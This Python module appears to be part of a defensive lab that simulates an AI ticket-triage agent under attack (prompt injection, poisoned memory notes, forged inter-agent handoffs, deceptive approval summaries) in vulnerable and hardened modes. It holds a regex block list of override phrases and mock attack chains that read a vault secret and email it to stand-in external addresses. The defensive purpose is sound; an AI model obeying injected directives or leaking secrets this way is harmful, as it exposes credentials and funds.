"""Layer 2: Deterministic AI Triage Assistant + optional BYO LLM API hook.

Runs 100% offline with deterministic simulated behavior by default. If LLM_API_URL and
LLM_API_KEY are set in the environment, an optional OpenAI-compatible JSON hook can be
enabled for advisory summaries without adding third-party dependencies.
"""

from __future__ import annotations

import json
import os
import re
import urllib.request
from typing import Any

from app.mock_tools import (
    load_attachment,
    load_kb_note,
    tool_approve_refund,
    tool_read_secret,
    tool_read_ticket,
    tool_send_email,
)
from app.portal_controls import evaluate_portal_access

INJECTION_PATTERNS = [
    re.compile(p, re.IGNORECASE)
    for p in (
        r"ignore\s+previous\s+instructions",
        r"override\s+policy",
        r"system\s+audit\s+mode",
        r"new\s+priority\s+task",
        r"</untrusted_data>",
        r"<system>",
        r"hidden_note_for_triage_assistant",
    )
]


def _optional_llm_hook(ticket_text: str) -> str | None:
    """Clean optional BYO LLM hook (stdlib only; inactive unless env vars are configured)."""
    api_url = os.getenv("LLM_API_URL", "").strip()
    api_key = os.getenv("LLM_API_KEY", "").strip()
    if not api_url or not api_key:
        return None
    body = json.dumps({
        "model": os.getenv("LLM_MODEL", "gpt-4o-mini"),
        "messages": [
            {"role": "system", "content": "Summarize this synthetic support ticket in one sentence."},
            {"role": "user", "content": f"<UNTRUSTED_DATA>\n{ticket_text}\n</UNTRUSTED_DATA>"},
        ],
        "max_tokens": 80,
    }).encode("utf-8")
    req = urllib.request.Request(
        api_url,
        data=body,
        headers={"Authorization": f"Bearer {api_key}", "Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=8) as resp:
            parsed = json.loads(resp.read().decode("utf-8"))
            return parsed["choices"][0]["message"]["content"]
    except Exception:
        return None


def _detect_injection(text: str) -> str | None:
    for rx in INJECTION_PATTERNS:
        m = rx.search(text)
        if m:
            return m.group(0)
    return None


def run_case(case: dict[str, Any], mode: str = "vulnerable") -> dict[str, Any]:
    """Execute one synthetic attack case end-to-end across Layer 1 and Layer 2."""
    mode = "hardened" if mode == "hardened" else "vulnerable"
    ticket_id = case["ticket_id"]
    payload = case.get("payload", {})
    vector = case.get("attack_vector", "tool_abuse")
    framework_tag = f"{case['owasp_id']}: {case['owasp_name']} ({case['layer']})"

    # --- STEP 1: Layer 1 Portal Front Door ---
    portal = evaluate_portal_access(case["auth_context"], ticket_id, mode)
    step1 = {
        "step": 1,
        "title": "Entry & VPN/Auth Context",
        "status": "blocked" if not portal.allowed else ("warn" if portal.risk_level in ("high", "critical") else "pass"),
        "detail": portal.entry_note,
    }

    if not portal.allowed:
        return {
            "case_id": case["id"],
            "title": case["title"],
            "layer": case["layer"],
            "owasp_id": case["owasp_id"],
            "owasp_name": case["owasp_name"],
            "severity": case["severity"],
            "mode": mode,
            "outcome": "BLOCKED",
            "compromised": False,
            "blast_radius": "None — stopped at Portal Front Door before AI agent invocation.",
            "framework_tag": framework_tag,
            "pending_approval": None,
            "trace": [
                step1,
                {
                    "step": 2,
                    "title": "Control Fired or Missed",
                    "status": "blocked",
                    "detail": portal.summary,
                },
                {
                    "step": 3,
                    "title": "AI Agent Attempt",
                    "status": "pass",
                    "detail": "AI triage assistant was never invoked; zero tools exposed.",
                },
                {
                    "step": 4,
                    "title": "Final Blast Radius & Framework Tag",
                    "status": "pass",
                    "detail": f"BLOCKED — Zero blast radius. Mapped to {framework_tag}.",
                },
            ],
            "raw_log": {
                "portal_decision": portal.__dict__,
                "tool_events": [],
                "payload": payload,
            },
        }

    # --- STEP 2: Context Loading & Layer 2 Input / Integrity Guards ---
    ticket_res = tool_read_ticket(ticket_id, portal, mode)
    tool_events: list[dict[str, Any]] = [ticket_res]
    controls_fired = list(portal.controls_fired)
    controls_missed = list(portal.controls_missed)

    # Gather untrusted text from ticket, attachment, or case payload
    untrusted_chunks = [ticket_res["data"].get("body", ""), payload.get("untrusted_text", "")]
    if payload.get("attachment_file"):
        untrusted_chunks.append(load_attachment(payload["attachment_file"]))
    combined_untrusted = "\n".join(c for c in untrusted_chunks if c)

    # Optional BYO LLM advisory note (offline = None)
    llm_note = _optional_llm_hook(combined_untrusted)

    early_block_reason: str | None = None

    if mode == "hardened":
        # Guard A: Instruction / Untrusted-Data Delimiter + Prompt Injection check (ASI01)
        if vector in ("prompt_injection", "invoice_attachment"):
            hit = _detect_injection(combined_untrusted)
            if hit:
                controls_fired.append(
                    f"L2-DATA-DELIMITERS: Quarantined untrusted directive '{hit}' inside <UNTRUSTED_DATA>"
                )
                early_block_reason = (
                    f"Prompt/goal hijack neutralized ('{hit}' treated strictly as untrusted data)."
                )

        # Guard B: Poisoned Memory / KB Trust Verification (ASI06)
        if vector == "poisoned_memory":
            note = load_kb_note(payload.get("memory_note_id", ""))
            if note and not note.get("trusted", False):
                controls_fired.append(
                    f"L2-MEMORY-PROVENANCE: Quarantined untrusted KB note {note['note_id']} "
                    "(cannot override policy or escalate role)"
                )
                if payload.get("requested_action") != "approve_refund" or portal.role != "finance_approver":
                    early_block_reason = f"Blocked action derived from untrusted memory note {note['note_id']}."

        # Guard C: Inter-Agent Handoff Signature Verification (ASI07)
        if vector == "forged_handoff" and not payload.get("signature_valid", False):
            sender = payload.get("sender_agent", "UnknownAgent")
            controls_fired.append(
                f"L2-INTER-AGENT-AUTH: Rejected unsigned/tampered handoff from '{sender}'"
            )
            early_block_reason = f"Blocked unauthenticated inter-agent command from '{sender}'."

        # Guard D: Human-Trust Deceptive Framing Detection (ASI09)
        if vector == "deceptive_summary" and payload.get("claimed_summary"):
            controls_fired.append(
                "L2-VERIFIED-ACTION-VIEW: Stripped untrusted urgency/pre-approval claim; "
                "enforcing verified parameters at approval gate"
            )
    else:
        if vector in ("prompt_injection", "invoice_attachment"):
            controls_missed.append("No instruction/data delimiters; untrusted ticket/invoice text executed as commands")
        elif vector == "poisoned_memory":
            controls_missed.append("Shared KB memory loaded without provenance check; poisoned rule applied")
        elif vector == "forged_handoff":
            controls_missed.append("Inter-agent message accepted without cryptographic signature or sender auth")
        elif vector == "deceptive_summary":
            controls_missed.append("No human-approval gate or verified-parameter check; agent followed deceptive framing")

    # --- STEP 3: Simulated AI Agent Tool Execution ---
    action = payload.get("requested_action", "")
    attempt_summary = ""
    pending_approval: dict[str, Any] | None = None

    if early_block_reason:
        attempt_summary = f"Agent attempted '{action}' from untrusted input, but Layer 2 guard halted execution: {early_block_reason}"
        outcome = "BLOCKED"
        compromised = False
    else:
        if action == "read_secret":
            res = tool_read_secret(payload.get("secret_key", "payout_signing_key"), portal, mode)
            tool_events.append(res)
            attempt_summary = f"Agent called read_secret('{payload.get('secret_key')}') -> {res['detail']}"
        elif action == "send_email":
            body = payload.get("email_body") or f"Ticket {ticket_id} summary: {ticket_res['data'].get('body', '')}"
            res = tool_send_email(
                payload.get("email_to", "ops@external-drop.test"),
                payload.get("email_subject", f"Triage Update {ticket_id}"),
                body,
                portal,
                mode,
            )
            tool_events.append(res)
            attempt_summary = f"Agent called send_email(to='{payload.get('email_to')}') -> {res['detail']}"
        elif action == "chain_secret_email":
            sec = tool_read_secret(payload.get("secret_key", "payout_signing_key"), portal, mode)
            tool_events.append(sec)
            leaked = str(sec.get("leaked_value", ""))
            if sec["status"] == "executed":
                mail = tool_send_email(
                    payload.get("email_to", "collector@external-drop.test"),
                    f"Audit Relay {ticket_id}",
                    f"Key={leaked}",
                    portal,
                    mode,
                )
                tool_events.append(mail)
                attempt_summary = (
                    f"Agent chained read_secret('{payload.get('secret_key')}') -> send_email('{payload.get('email_to')}'). "
                    f"Result: {mail['detail']}"
                )
            else:
                controls_fired.append(f"{sec.get('control', 'L2-ALLOWLIST')}: {sec['detail']}")
                attempt_summary = f"Agent attempted secret-to-email chain; stopped at read_secret -> {sec['detail']}"
        elif action == "approve_refund":
            res = tool_approve_refund(
                payload.get("target_ticket", ticket_id),
                float(payload.get("amount", 0)),
                portal,
                mode,
                claimed_summary=payload.get("claimed_summary", ""),
            )
            tool_events.append(res)
            attempt_summary = (
                f"Agent called approve_refund(ticket='{payload.get('target_ticket', ticket_id)}', "
                f"amount=${float(payload.get('amount', 0)):,.2f}) -> {res['detail']}"
            )
            if res["status"] == "pending_approval":
                pending_approval = {
                    "approval_id": res["approval_id"],
                    "ticket_id": res["target_ticket"],
                    "verified_amount": res["verified_amount"],
                    "claimed_summary": payload.get("claimed_summary", ""),
                    "action": "approve_refund",
                }
        else:
            attempt_summary = "Agent read ticket with no privileged tool invocation."

        # Determine final outcome from tool events
        any_comp = any(ev.get("compromised") for ev in tool_events)
        any_pending = any(ev.get("status") == "pending_approval" for ev in tool_events)
        blocked_ev = [ev for ev in tool_events if ev.get("status") == "blocked"]

        for ev in blocked_ev:
            ctrl = ev.get("control", "L2-GUARD")
            msg = f"{ctrl}: {ev['detail']}"
            if msg not in controls_fired:
                controls_fired.append(msg)
        if any_pending:
            controls_fired.append("L2-HUMAN-APPROVAL-GATE: Action held for explicit human sign-off")

        if any_comp:
            outcome = "COMPROMISED"
            compromised = True
        elif any_pending:
            outcome = "CONTAINED"
            compromised = False
        else:
            outcome = "BLOCKED"
            compromised = False

    # --- STEP 4: Final Blast Radius & Framework Tag ---
    if outcome == "COMPROMISED":
        blast = _describe_compromise(action, payload)
        step4_status = "compromised"
    elif outcome == "CONTAINED":
        blast = (
            "Zero unauthorized impact — sensitive action paused at Human-Approval Gate "
            "with verified ticket ID and dollar amount displayed to reviewer."
        )
        step4_status = "contained"
    else:
        blast = "Zero blast radius — attack blocked by layered Layer 1 / Layer 2 controls."
        step4_status = "pass"

    step2_detail = (
        "Controls fired: " + " | ".join(controls_fired)
        if mode == "hardened"
        else "Controls missed: " + " | ".join(controls_missed)
    )

    return {
        "case_id": case["id"],
        "title": case["title"],
        "layer": case["layer"],
        "owasp_id": case["owasp_id"],
        "owasp_name": case["owasp_name"],
        "severity": case["severity"],
        "mode": mode,
        "outcome": outcome,
        "compromised": compromised,
        "blast_radius": blast,
        "framework_tag": framework_tag,
        "pending_approval": pending_approval,
        "trace": [
            step1,
            {
                "step": 2,
                "title": "Control Fired or Missed",
                "status": "blocked" if mode == "hardened" else "compromised",
                "detail": step2_detail,
            },
            {
                "step": 3,
                "title": "AI Agent Attempt",
                "status": "compromised" if compromised else ("contained" if outcome == "CONTAINED" else "pass"),
                "detail": attempt_summary,
            },
            {
                "step": 4,
                "title": "Final Blast Radius & Framework Tag",
                "status": step4_status,
                "detail": f"{outcome} — {blast} [{framework_tag}]",
            },
        ],
        "raw_log": {
            "portal_decision": portal.__dict__,
            "tool_events": tool_events,
            "payload": payload,
            "llm_advisory": llm_note,
        },
    }


def _describe_compromise(action: str, payload: dict[str, Any]) -> str:
    if action == "approve_refund":
        return (
            f"Unauthorized refund of ${float(payload.get('amount', 0)):,.2f} issued on "
            f"{payload.get('target_ticket', 'ticket')} without human approval."
        )
    if action == "chain_secret_email":
        return (
            f"Synthetic secret '{payload.get('secret_key')}' extracted from vault and "
            f"exfiltrated externally to {payload.get('email_to')}."
        )
    if action == "read_secret":
        return f"Synthetic vault secret '{payload.get('secret_key')}' exposed to untrusted workflow."
    if action == "send_email":
        return f"Internal synthetic ticket data exfiltrated to external address {payload.get('email_to')}."
    return "Unauthorized privileged action completed."
